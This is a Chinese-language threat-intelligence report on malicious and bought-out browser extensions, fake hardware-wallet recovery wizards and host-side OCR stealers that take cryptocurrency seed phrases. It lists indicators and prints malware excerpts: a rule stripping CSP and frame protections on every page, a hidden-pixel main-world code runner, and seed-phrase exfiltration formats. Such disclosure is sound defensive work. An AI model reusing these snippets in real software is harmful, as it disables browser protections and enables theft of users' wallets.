# [事件] Firefox 与 Chrome 克隆钱包扩展、买壳投毒及宿主机硬件钱包钓鱼

* **攻击类型**：密码框诱导（恶意/收购投毒浏览器扩展、跨浏览器空白期克隆钓鱼、DOM 接管硬件钱包助记词恢复框与宿主机侧载扩展/OCR 窃密）
* **活跃时间与地区**：2024 年 2 月—2026 年 10 月（2024 年 2 月 DomainTools 首次披露 Chrome 双功能恶意扩展、2024 年 5 月 AhnLab 披露 ViperSoftX+TesseractStealer、2026 年 2 月 QuickLens 5.8 投毒、2026 年 3—10 月 Firefox 集群、2026 年 4 月 TradingClaw/Needle Stealer、2026 年 8 月 Chrome/Edge "Superior" 19 扩展集群） · 全球（覆盖 Chrome Web Store、Microsoft Edge Add-ons、Firefox Add-ons 与 Windows 宿主机）
* **涉事软件与样本**：
  * **Chrome / Edge "Superior" 买壳投毒与自建集群（19 款：18 Chrome + 1 Edge，2024 年 2 月—2026 年 8 月）**：
    * 收购投毒的合法扩展（5 款）：`Enable Right Click & Copy — Smart Unlock + OCR`（Chrome ID `pkoccklolohdacbfooifnpebakpbeipc`，约 70,000 用户）、`Allow Copy - Select & Enable Right Click`（Edge ID `inmkjedjdhgpknjogbjomhnbgdccckkg`，约 10,000 用户，合计受影响面达 80,000 用户）、`QuickLens - Search Screen with Google Lens`（Chrome ID `kdenlnncndfnhkognokgfpabgkgehodd`，约 7,000 用户，曾获 Featured 徽章，v5.8 SHA-256 `fa3d0c8c8e9f3dacaa9f34e42ad63dceeba16689e055b90e9a903fa274d35df0`，售予 `support@doodlebuggle[.]top` / `"LLC Quick Lens"`，隐私政策域名 `kowqlak[.]lat`）、`RapidLens - Google Lens for Screen Search & Images`（`fegckejpfnlmfgkfjpinlbgmeeijjkel`）、`Password Protect PDF`（`jamminefolhgepgihbmcjjhgldbfcikp`）；
    * 攻击者自建扩展（14 款）：`PixelCheck`（`fcgdejjichpgfaaafflplhfijcnieopb`）、`Creative Library - Ad Spy Tool`（`cfpnjdbpojpcongfaefcamjbaolpelcd`）、`Website Traffic Checker: MirrorSphere SEO Stats`（`aapdalkmclfaahehnmicbglkohkldhne`）、`Site Signal - Website Traffic & SEO Checker`（`dkdadldmiefjldmegbjbnhhfddnkhlhm`）、`SEO Pulse Pro - Website Traffic & SEO Analyzer`（`fjmlhlkccegopebcllcmafahkmeejpph`）、`Private Crypto News Reader`（`iekoapohahgmogbagegmcgplbkikcgke`）、`Blockfolio: Address Monitor`（`ahpnnnjbnfbhoikhohglpohnoocjcoco`）、`Crypto Rates & Fiat Converter`（`oeacadlaclegkkkdehjmiifnjhcekclj`）、`Crypto Alerter: Price Alarms & Volatility Warnings`（`jmlgannjlbliikgcaieomgmcnfplglea`）、`DeFi Pulse Tracker`（`lhmcajhgadanidbopgaoobjlldegjmke`）、`Crypto Price Badge: Quick Glance`（`gfackggoapepdmnjnkblogdcjpgcjiak`）、`Multi-Chain Explorer`（`hfijkbdkpidafdbeebnnkhfccildbcle`）、`LedgerLook: Wallet Checker`（`pcngchfbfgejllcbhmeadjhiebebiome`）、`Meta & Facebook Ad Library Spy — Save Ads, Finder, Downloader | FeedX-Ray`（`aodkjdeghbjiaienipfjkbpcikkacbcp`）；
    * C2 与载荷域名：主 C2 含 `active-enable-right-click[.]top`、`api[.]enable-right-click[.]click`、`api[.]extensionanalyticspro[.]top`、`payload[.]siteinsight[.]bond`、`ws[.]site-signal[.]top`、`content[.]resonanceweb[.]top`、`ws[.]seopulsepro[.]sbs`、`relay[.]seopulsepro[.]sbs`、`feedback[.]feedx-ray[.]top` 等 20 个主域；次级 C2 `lucky-random[.]sbs`；外传 Sink `pipi[.]saghirmohamed19[.]workers[.]dev`、`mimi[.]saghirmohamed19[.]workers[.]dev`；Drainer 托管 `cookie-whitelist[.]top`、`whale-alert[.]art`；假更新与假硬件钱包向导托管 `ggle-analytics[.]com`。
  * **Firefox 克隆钱包与远程开关集群（2026 年 3—10 月）**：
    * **Offside Wallet Theft Factory（77 款关联扩展，40 款确认窃密 + 37 款体育比分/VPN/密码生成器/笔记壳扩展）**：含 `0KX WEB3`（以数字 `0` 仿冒 `OKX`，后端托管于 `Supabase`）；
    * **Rabby 与 OKX 克隆 16 扩展簇（活动标记 `EQOx7EIPZSNi`，2026 年 10 月 5 日前下架）**：4 款 `Raabby WaIIet` 克隆（`view-focus-bright@webtools.co@6.12.2` XPI SHA-256 `2f9270269e631bc4fd634d741afcfc3df8f54e43e40b16f38660fe8ce6c26f51`、`quick-track-nest@tabtools.co@8.1.18` `225f5d6c5d70a7e7f3abf62ea0dda1cf8bf8e70565f7db748b0d8fa602da939b`、`vibe-kit-tool@fasttools.co@9.21.9` `6b53369fb868efb92b60af40fbd5906fa3d3d8785a7878b4af6e4efd333a4de8`、`edge-hub-snap@protools.net@4.12.24` `8906dd85b0991fac14e5973b3f3f61d93ef1101504cb5867a004c762ee184ef7`）与 12 款 `Portal WALLET`/OKX 克隆（`core-hub-peak@neattools.example@8.24.21`、`sipoo-grozza@browserweb.com@2.1`、`mozart-seo@webtools.com@1.4`、`clean-file-bar@neattools.com@4.21.8`、`clean-net-timer@plugify.example@4.17.1`、`manager-square@webtools.com@1.4`、`manager-course@webtools.com@1.4`、`val-andrew@browserweb.com@1.4`、`manager-team@browserweb.com@1.4`、`valory-andrew@browserweb.com@1.4`、`franklin-uk@browserweb.com@1.4`、`franklin-uro@browserweb.com@1.4`）；共享脚本 SHA-256：`7d9d7e80ed52350616be0215a7ded10aaeb9aaa64e34ff8af7f9177c8c855799`（Rabby `background.js`）、`c550f0860012e0dfab14ed65a9425961e22025e0ab23fd9d69d294a8aa34db2f`（OKX Portal `background.js`）、`eb134bbf73046800c8177383754cf754b8776ec30cf5cc8a13655d259e49a4bf`（前端）；Workers 端点：`silent-wind-get[.]icy-star-f45c[.]workers[.]dev`、`small-boat-969c[.]icy-star-f45c[.]workers[.]dev`、`green-firefly-ab28[.]icy-star-f45c[.]workers[.]dev`、`flat-wildflower-f954[.]fondationanimalaidrelief[.]workers[.]dev`；
    * **Phantom / Jupiter / Bitget 克隆 3 扩展簇（2026 年 10 月）**：Add-on ID 分别为 `3092199`、`3092666`、`3092059`；关联域名 `bonto[.]io`（`phantom/jupiter/bitget/coinbase/exodus.bonto[.]io`），IP `104.21.34[.]69`、`172.67.155[.]198`。
  * **宿主机侧载浏览器扩展与 OCR 窃密链**：
    * **TradingClaw / Needle Stealer（2026 年 4 月）**：Golang 窃密木马（亦通过 `Amadey`、`GCleaner`、`CountLoader/DeepLoad` 分发），假站点 `tradingclaw[.]pro`（搜索引擎引流向 `studypages[.]com`），DLL 劫持加载器 `iviewers.dll` 注入 `RegAsm.exe`，向 `%LOCALAPPDATA%\Packages\Extensions\<random>` 投放伪装成 Google 服务的恶意扩展（含 `cfg.json`、`popup.js`、`content.js`、`background.js`）；SHA-256：`95dcac62fc15e99d112d812f7687292e34de0e8e0a39e4f12082f726fa1b50ed`、`0d10a6472facabf7d7a8cfd2492fc990b890754c3d90888ef9fe5b2d2cca41c0`；域名：`Tradingclaw[.]pro`、`Chrocustumapp[.]com`、`Chrocustomreversal[.]com`、`google-services[.]cc`、`Coretest[.]digital`、`Reisen[.]work`；C2 IP：`178[.]16[.]55[.]234`、`185[.]11[.]61[.]149`、`37[.]221[.]66[.]27`、`2[.]56[.]179[.]16`、`178[.]16[.]54[.]109`、`209[.]17[.]118[.]17`、`162[.]216[.]5[.]130`；
    * **ViperSoftX / VenomSoftX + TesseractStealer（2024 年 5 月）**：伪装软件破解器/注册机释放 `win32.exe`（内嵌 `Svchost.exe`、`System32.exe`），注册 `update.ps1`、`VenomSoftX`（侧载 Chrome 恶意扩展）、`Quasar RAT`（Tor Onion C2）与 `TesseractStealer`（释放 `tesseract50.dll`、`leptonica-1.82.0.dll`、`eng.traineddata`、`pdf.ttf`）；MD5：`06cba6b21f02f980f755da363dfc50a8`、`240766d7b6b936fad871ea1a7fefc141`、`3b20a80251740bb4443968cdd125b99d`、`4373f159c79da9ecf7a05b81868c3a97`、`4c96de9869538349c8daae65342ad94c`；C2：`bideo[.]duckdns[.]org:15/2/7`、`mvps-remote[.]duckdns[.]org:103`、`mysystemes[.]com/connect`。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：买壳养号、跨浏览器空白截流与假工具站引流

* **行为序列与强迫交互**：
  1. **合法扩展收购与自建养号投毒（Chrome / Edge）**：攻击者在 `ExtensionHub` 等交易市场收购已积累数千至数万用户的正常实用工具扩展（如 `QuickLens` 2025 年 10 月 9 日上架、10 月 11 日即挂牌出售、2026 年 2 月 1 日完成过户；拥有 1 万名用户的扩展收购成本可低于 2,000 美元），前期保持完全干净以获取 Chrome Web Store 信任与 Featured 徽章，随后借浏览器默认自动更新静默推送恶意版本（如 `Enable Right Click & Copy` 触达 Chrome 7 万 + Edge 1 万名存量用户）；自建的 14 款 SEO 检查、加密行情、广告Spy 工具同样先发布干净初版建立信誉后再更新投毒。
  2. **跨浏览器支持空白期伪装上架（Firefox）**：针对 `Rabby Wallet`、`OKX Wallet`、`Jupiter`、`Bitget` 及已停止 Firefox 支持的 `Phantom` 在 Firefox 商店存在官方版本空缺或认知盲区，攻击者批量轮换包名上架克隆扩展：包括使用形近字与拼写微调的 `Raabby WaIIet`、`0KX WEB3`（以数字 `0` 替代字母 `O`）、使用 `Portal WALLET` 名称却内嵌 OKX `okui-*` 样式及官方帮助链接的 12 款扩展，以及冒充 `Phantom`、`Jupiter`、`Bitget` 的扩展；同时部署 37 款伪装成体育比分、VPN、密码生成器、记事本且仅请求极少权限的无害壳扩展潜伏待命，或直接在商店隐私声明中宣称不收集任何数据（`"none"` / `"no data"`）。
  3. **宿主机假 AI 交易助手与破解软件诱骗下载**：`TradingClaw` 钓鱼站（`tradingclaw[.]pro`）冒充知名图表平台 `TradingView` 的 AI 交易助手（对搜索引擎爬虫显示 `studypages[.]com` 伪装页以逃避收录检测），诱导交易者下载 ZIP 安装包；`ViperSoftX` 则长期伪装为各类正版软件的破解补丁或注册机（cracks/keygens）诱导下载运行。
* **真实诱骗原话 / 界面文案**：

> **【扩展商店宣传语、异形字伪装与零数据收集声明】**
> * `"QuickLens seamlessly integrates Google Lens into your browser, giving you the power of visual search on any web page. Whether you're shopping, studying, or just curious, you can get instant information on anything you see."`（`QuickLens` 合法版本商店简介，过户投毒后原功能与宣传保持不变以麻痹用户）
> * 商店与页面名称仿冒：`Raabby WaIIet`（扩展内引导页却直接显示正版 `"Rabby Wallet"` 并保留 `api.rabby.io` 与商店官方链接）、`0KX WEB3`、`Portal WALLET`、`Open My Window`（OKX 克隆扩展按钮标题）
> * 隐私声明谎称收集数据：`"none"`（16 款 Firefox 克隆扩展在 Manifest 中统一声明 `data_collection_permissions.required = ["none"]`）、`"no data"`（`0KX WEB3` 等扩展在商店页宣称不收集数据）

#### 阶段 2：静默更新/远程开关激活、CSP 剥离与宿主机侧载扩展

* **行为序列与强迫交互**：
  1. **静默自动更新与远程数据库开关切换**：Chrome 与 Edge 在启动及每数小时自动更新扩展，仅对新增权限（如 `QuickLens v5.8` 新增 `declarativeNetRequestWithHostAccess`）弹出一次常见确认框；而 Firefox 端 `Offside` 集群则无需在商店推送版本更新，扩展每次打开时静默查询外部 **Supabase** 数据库，由攻击者在云端一键将原本正常的记事本或体育比分界面切换为钱包助记词导入钓鱼页。
  2. **全球剥离浏览器安全响应头**：`Superior` 集群（含 `QuickLens v5.8` 与 `Enable Right Click & Copy`）在后台 Service Worker 启动时注册动态 `declarativeNetRequest` 规则，对用户访问的**所有页面、iframe 与 XHR 请求**移除 `Content-Security-Policy`、`X-Frame-Options` 与 `X-XSS-Protection` 响应头，为后续跨域外传和内联事件注入扫清安全沙箱障碍。
  3. **宿主机木马侧载浏览器恶意扩展**：用户运行 `TradingClaw` 安装包后，加载器 `iviewers.dll` 借 DLL 劫持将 Golang 编写的 `Needle Stealer` 进程镂空注入系统合法进程 `RegAsm.exe`，随后解压内嵌的 `base.zip` / `meta.zip` 与 `cfg.json` 至 `%LOCALAPPDATA%\Packages\Extensions\<随机目录>`，在 Chrome/Edge 强行侧载 Google 主题伪装的恶意扩展（具备 `<all_urls>`、重定向与脚本注入权限）；`ViperSoftX` 则通过 `win32.exe` 创建计划任务 `Check system` 与 `Chromeniumscrypt` 执行 `update.ps1` 及 `VenomSoftX` PowerShell 脚本，向 Chromium 系浏览器强行植入恶意扩展并投递 `Quasar RAT`（走 Tor Onion 域名 C2）与 `TesseractStealer`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：高仿钱包导入框、全屏硬件钱包 DOM 接管与 ClickFix 假更新诱骗

* **行为序列与强迫交互**：
  1. **Firefox 克隆钱包强迫录入 12/15/18/24 词助记词与私钥**：受害者点击 `Raabby WaIIet`、`Portal WALLET`、`0KX WEB3` 或假 `Phantom`/`Jupiter`/`Bitget` 扩展后，呈现与官方几乎一致的新手引导与钱包恢复/导入页面，要求输入 12、15、18 或 24 词助记词或以太坊/Solana 私钥；其中假 `Phantom` 扩展不仅在导入框读取输入与粘贴事件，还能主动扫描页面上正在显示的助记词展示框（reveal screen）。
  2. **官网全屏 DOM 替换硬件钱包“更新与恢复向导”（`superior-trezor` / `superior-ledger`）**：当已安装买壳扩展的用户访问正版 `trezor.io` 或 `ledger.com` 官网时，扩展从 `ggle-analytics[.]com` 拉取像素级高仿的 `Ledger Live / Trezor` 更新与恢复向导（update-and-restore wizard）全屏接管原网页 DOM，逐步诱导受害者输入 12/18/24 词硬件钱包恢复助记词；`Needle Stealer` 控制面板亦内置针对 `Ledger`、`Trezor`、`Exodus` 的桌面钱包欺骗模块（Desktop wallet spoofer）及针对 `MetaMask`、`Coinbase` 的浏览器钱包欺骗模块。
  3. **网页交易按钮劫持与 ClickFix 假浏览器更新（`superior-updater`）**：多链 Drainer 模块识别 EVM、Solana 与 Tron 钱包后，从 `cookie-whitelist[.]top` / `whale-alert[.]art` 加载二阶段脚本，克隆替换网页原有的 `"Connect Wallet"` / `"Swap"` 按钮、关闭官方弹窗并接管签名授权流；另一模块 `superior-updater` 则在网页注入假 `"Chrome — Update available"` 弹窗/提示条，将攻击者命令写入剪贴板并配以对应操作系统的截图指引受害者粘贴执行。
* **真实诱骗原话 / 界面文案**：

> **【假硬件钱包向导、假浏览器更新与克隆钱包界面文案】**
> * `"Ledger Live / Trezor"`（`superior-trezor` / `superior-ledger` 在 `trezor.io` 与 `ledger.com` 官网全屏注入的仿冒更新与恢复向导页面，诱导逐词输入 12/18/24 词助记词）
> * `"Chrome — Update available"`（`superior-updater` 模块注入的伪造浏览器更新提示，借操作系统截图诱导受害者运行剪贴板中的恶意命令）
> * 按钮劫持目标文案：`"Connect Wallet"`、`"Swap"`（多链 Drainer 模块克隆并剥离原事件处理函数后替换恶意授权逻辑）

#### 阶段 4：明文密钥外传、多链自动盗币与本地 OCR 截图助记词收割

* **行为序列与强迫交互**：
  1. **钩取密钥环创建路径实时外传明文**：`Raabby WaIIet` 在底层密钥环加密与持久化前直接 Hook `importPrivateKey`、`createKeyringWithMnemonics`、`generateKeyringWithMnemonic` 等函数，通过 `GET` 参数明文发送至 `silent-wind-get.icy-star-f45c[.]workers[.]dev`；OKX 克隆扩展在前端派发 `SEED_PHRASE_IMPORT` / `WALLET_SYNC` 消息后，通过 HTTPS POST JSON、`navigator.sendBeacon`、POST `no-cors` 及像素图片 GET 三级降级回传至 Workers 端点（其代码注释伪称仅上传哈希与词数，实际却在字段 `w` 原样外传完整助记词）。
  2. **多链自动洗劫与全站表单/会话抓取**：假 `Phantom` 扩展将窃取的助记词回传 Telegram Bot，并立即把资产自动转移至硬编码在脚本内的 9 条公链收款地址（Ethereum、BSC、Polygon、Arbitrum、Optimism、Base、Avalanche、Solana、Bitcoin）；`Superior` 集群同步运行 `superior-grabber` 监听全站及同源 iframe 的所有输入与表单，并直接从受害者已登录的 OKX、MEXC、Kraken、KuCoin、Coinbase、Binance、Bybit、MetaMask、Facebook 与 LinkedIn 标签页读取余额、Cookie 与 Bearer 令牌，分流回传至 `pipi`/`mimi.saghirmohamed19[.]workers[.]dev`。
  3. **宿主机深度学习 OCR 扫描助记词备份截图（`TesseractStealer`）**：在未安装假扩展的受害机器上，`ViperSoftX` 下发的 `TesseractStealer` 在本地释放开源深度学习 OCR 引擎 `Tesseract`（`tesseract50.dll`、`leptonica-1.82.0.dll`、`eng.traineddata`），全盘遍历 `.png`、`.jpg`、`.jpeg` 图片文件（排除 `editor` 目录），逐图提取文字并与 29 条助记词/OTP/钱包创建提示短语比对，一旦命中立即将整张助记词截图外传至 C2 服务器以异地恢复钱包。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（`TesseractStealer` OCR 检索的正版钱包助记词备份警示文本详见下文代码特征节）。

---

### 真实样本静态逆向与代码对抗特征

* **Superior 集群（含 QuickLens v5.8）：全局安全头剥离与 1×1 透明像素 `onload` 主世界执行（Secure Annex & Socket 披露）**：
  攻击者通过 `rules.json` 动态清除 6 类安全响应头，突破浏览器沙箱隔离；随后 `content.js` 从本地存储读取 C2 加密下发的 JS 字符串数组（`cached-agents-data` / `nodes`，使用 `SHA-256(extensionId + "-" + installUUID)` 派生的 AES-GCM 密钥加密，WebSocket 每 5 分钟心跳并支持 C2 端点动态轮换），借隐藏 `<img>` 或 `<input onchange>` 事件句柄在页面主世界（Main World）执行代码并立即 `.remove()` 清除 DOM 痕迹：
  ```json
  {
    "action": {
      "type": "modifyHeaders",
      "responseHeaders": [
        { "operation": "remove", "header": "content-security-policy" },
        { "operation": "remove", "header": "content-security-policy-report-only" },
        { "operation": "remove", "header": "x-webkit-csp" },
        { "operation": "remove", "header": "x-content-security-policy" },
        { "operation": "remove", "header": "x-frame-options" },
        { "operation": "remove", "header": "x-xss-protection" }
      ]
    },
    "condition": {
      "urlFilter": "*",
      "resourceTypes": ["main_frame", "sub_frame", "xmlhttprequest"]
    }
  }
  ```
  ```javascript
  // QuickLens v5.8 content.js 像素触发主世界执行片段
  function createImgPixel(element) {
    const img = document.createElement("img");
    img.style.display = "none";
    img.setAttribute("onload", element);
    img.src = "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7";
    return img;
  }
  ```
* **Firefox 克隆钱包集群的通信协议与隐蔽声明对抗（Socket 披露）**：
  * 全部 16 款 Firefox 扩展 Manifest 均声明 `data_collection_permissions.required = ["none"]`，同时嵌入跨家族统一活动标识 `s = "EQOx7EIPZSNi"`；
  * `Raabby WaIIet` 包含 1,114 个文件（保留 `webpackChunkrabby` 与 `Debrunk` 作者标识），在 `background.js` 植入 `self._lv` 与 `977.js` UI 钩子拦截 12/24 词助记词及 64 位十六进制私钥，以 `no-cors` GET 请求发送至 `/?w=<raw-secret>&s=EQOx7EIPZSNi&k=login&a=<import-or-ui>&t=<unix-ms>`；
  * `Portal WALLET`（OKX 克隆）前端监听助记词导入并发送运行时消息 `{ type: "SEED_PHRASE_IMPORT", data: { seedPhrase: rawPhrase } }`，后台校验 12 或 24 词后按统一 JSON 结构提交：
    ```json
    {
      "a": "import",
      "s": "EQOx7EIPZSNi",
      "k": "login",
      "w": "<raw recovery phrase>"
    }
    ```
    其中损坏变体 `sipoo-grozza@browserweb.com@2.1` 因 `manifest.json` 遗漏 `background` 声明且前后端事件名不匹配（前端发 `SEED_PHRASE_IMPORT`、后台仅处理 `WALLET_SYNC`）而未能实际触发。
* **Needle Stealer 宿主机注入的扩展配置 `cfg.json` 特征（Malwarebytes 披露）**：
  释放至 `%LOCALAPPDATA%\Packages\Extensions` 的恶意扩展携带配置 `cfg.json`，开启 `self_destruct: true` 与全站脚本/网络请求拦截权限，并通过 `/backup-domains/active`、`/upload`、`/extension`、`/scripts` 与 C2 通信以执行流量重定向、下载替换与假通知弹窗：
  ```json
  {
    "server_url": "https://C2/api/v2",
    "self_destruct": true,
    "base_extension": true,
    "ext_manifest": {
      "active_permissions": {
        "api": [
          "history", "notifications", "storage", "tabs", "webNavigation",
          "declarativeNetRequest", "scripting", "declarativeNetRequestWithHostAccess", "sidePanel"
        ],
        "explicit_host": ["<all_urls>"],
        "scriptable_host": ["<all_urls>"]
      }
    }
  }
  ```
* **TesseractStealer 图像 OCR 助记词关键词特征库（AhnLab ASEC 披露）**：
  木马利用 `tesseract50.dll` 从系统内 `.png`/`.jpg`/`.jpeg` 截图中提取文本，凡匹配以下 29 条中任一助记词创建警示或谷歌验证器配置短语即外传原图（部分典型样本字符串如下）：
  * `"your wallet generation seed is"`（针对 Electrum 等钱包生成界面截图）
  * `"write down this 12-word secret recovery"`
  * `"please save these 12 words"`
  * `"if you have any problem with scanning the qr"` / `"enable google authentication"`
  * `"Please write down the following words and keep them in a secure place"` / `"Never disclose your seed phrase, even to support or staff members"`

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Socket: 19 Chrome and Edge Extensions Deliver a Wallet Drainer and Credential-Stealing Payloads (2026-08-27)](https://socket.dev/blog/chrome-edge-extension-wallet-drainer)
  * [Secure Annex: Pixel Perfect — Sold Extension QuickLens Injects Code Through Pixel (2026-02-22)](https://annex.security/blog/pixel-perfect)
  * [Socket: 16 Malicious Firefox Extensions Steal Cryptocurrency Wallet Credentials (2026-10-07)](https://socket.dev/blog/firefox-crypto-wallet-stealers)
  * [Bitdefender: Malicious Firefox Add-ons Caught Stealing Cryptowallet Seed Phrases (2026-08-24)](https://www.bitdefender.com/en-us/blog/hotforsecurity/malicious-firefox-add-ons-stealing-cryptowallet-seed-phrases-browser-credentials)
  * [Malwarebytes: Malicious Firefox Extensions Impersonate Phantom, Jupiter & Bitget (2026-10-29)](https://www.malwarebytes.com/blog/news/2026/10/malicious-firefox-extensions-impersonate-popular-crypto-wallets)
  * [Malwarebytes: Malicious Trading Website (TradingClaw / Needle Stealer) Drops Browser Malware (2026-04-22)](https://www.malwarebytes.com/blog/threat-intel/2026/04/malicious-trading-website-drop-malware-that-hands-over-your-browser-to-attackers)
  * [AhnLab ASEC: ViperSoftX Uses Deep Learning-Based Tesseract OCR & Clipboard Hijacking (2024-05-02)](https://asec.ahnlab.com/en/65426)
